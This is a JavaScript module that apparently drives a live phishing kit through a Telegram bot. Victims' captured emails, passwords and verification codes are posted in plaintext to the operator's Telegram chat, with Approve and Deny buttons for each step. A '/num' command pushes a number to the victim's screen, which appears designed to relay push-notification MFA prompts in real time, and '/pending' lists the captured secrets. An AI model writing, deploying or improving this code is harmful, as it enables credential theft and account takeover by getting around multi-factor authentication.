'use strict';

const pending = require('./pending');

const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT = process.env.TELEGRAM_CHAT_ID;
const API = TOKEN ? `https://api.telegram.org/bot${TOKEN}` : null;

let offset = 0;
let running = false;

const enabled = () => Boolean(API);

const esc = (s) =>
  String(s ?? '').replace(/[&<>]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c]));

async function call(method, body) {
  try {
    const res = await fetch(`${API}/${method}`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });
    const json = await res.json();
    if (!json.ok && json.description) {
      console.error(`[telegram] ${method}: ${json.description}`);
    }
    return json;
  } catch (err) {
    console.error(`[telegram] ${method} failed:`, err.message);
    return { ok: false };
  }
}

function label(rec) {
  if (rec.step === 'email') return 'Email';
  if (rec.step === 'password') return 'Password';
  if (rec.step === 'code') return 'Verification code';
  return rec.step;
}

function body(rec) {
  const p = rec.payload;
  if (rec.step === 'email') return p.email;
  if (rec.step === 'password') return p.password;
  if (rec.step === 'code') return p.code || '(resend)';
  return JSON.stringify(p);
}

async function notify(rec) {
  if (!enabled()) return;
  if (!CHAT) {
    console.log('[telegram] no TELEGRAM_CHAT_ID set — request not delivered');
    return;
  }
  await call('sendMessage', {
    chat_id: CHAT,
    parse_mode: 'HTML',
    text:
      `<b>${esc(label(rec))}</b>\n<code>${esc(body(rec))}</code>\n\n` +
      `Approve or deny below. Send <code>/num 42</code> to set the push number.`,
    reply_markup: {
      inline_keyboard: [
        [
          { text: 'Approve', callback_data: `ok:${rec.id}` },
          { text: 'Deny', callback_data: `no:${rec.id}` },
        ],
      ],
    },
  });
}

async function handleUpdate(u) {
  if (u.callback_query) {
    const [verb, id] = String(u.callback_query.data || '').split(':');
    const status = verb === 'ok' ? 'approved' : 'denied';
    const rec = pending.decide(id, status);

    await call('answerCallbackQuery', {
      callback_query_id: u.callback_query.id,
      text: status === 'approved' ? 'Approved' : 'Denied',
    });

    if (rec) {
      await call('editMessageText', {
        chat_id: u.callback_query.message.chat.id,
        message_id: u.callback_query.message.message_id,
        parse_mode: 'HTML',
        text: `${status === 'approved' ? '✅' : '❌'} <b>${esc(label(rec))}</b>\n<code>${esc(
          body(rec)
        )}</code>`,
      });
    }
    return;
  }

  const msg = u.message;
  const text = (msg?.text || '').trim();
  const chatId = msg?.chat?.id;
  if (!chatId) return;

  if (text === '/start' || text === '/id') {
    return call('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      text:
        `Your chat id is <code>${chatId}</code>\n\n` +
        `Put it in Render as <code>TELEGRAM_CHAT_ID</code>, then redeploy.\n\n` +
        `After that: approve or deny each request with the buttons, and send ` +
        `<code>/num 42</code> to push a number to the screen.`,
    });
  }

  if (text.startsWith('/num')) {
    const value = text.split(/\s+/)[1];
    if (!value) return call('sendMessage', { chat_id: chatId, text: 'Usage: /num 42' });
    const target = pending.newestOpen('code') || pending.newestOpen();
    if (!target) return call('sendMessage', { chat_id: chatId, text: 'Nothing is waiting.' });
    pending.setNumber(target.id, value);
    return call('sendMessage', { chat_id: chatId, text: `Number ${value} sent to the screen.` });
  }

  if (text === '/pending') {
    const open = pending.listOpen();
    if (!open.length) return call('sendMessage', { chat_id: chatId, text: 'Nothing is waiting.' });
    return call('sendMessage', {
      chat_id: chatId,
      text: open.map((r) => `${r.step}: ${body(r)}`).join('\n'),
    });
  }
}

async function loop() {
  if (!enabled() || running) return;
  running = true;
  while (running) {
    try {
      const { result } = await call('getUpdates', {
        offset,
        timeout: 25,
        allowed_updates: ['message', 'callback_query'],
      });
      for (const u of result || []) {
        offset = u.update_id + 1;
        await handleUpdate(u);
      }
    } catch {
      await new Promise((r) => setTimeout(r, 3000));
    }
  }
}

function start() {
  if (!enabled()) {
    console.log('[telegram] disabled — set TELEGRAM_BOT_TOKEN');
    return;
  }
  console.log('[telegram] polling');
  loop();
}

function stop() {
  running = false;
}

module.exports = { start, stop, notify, enabled };
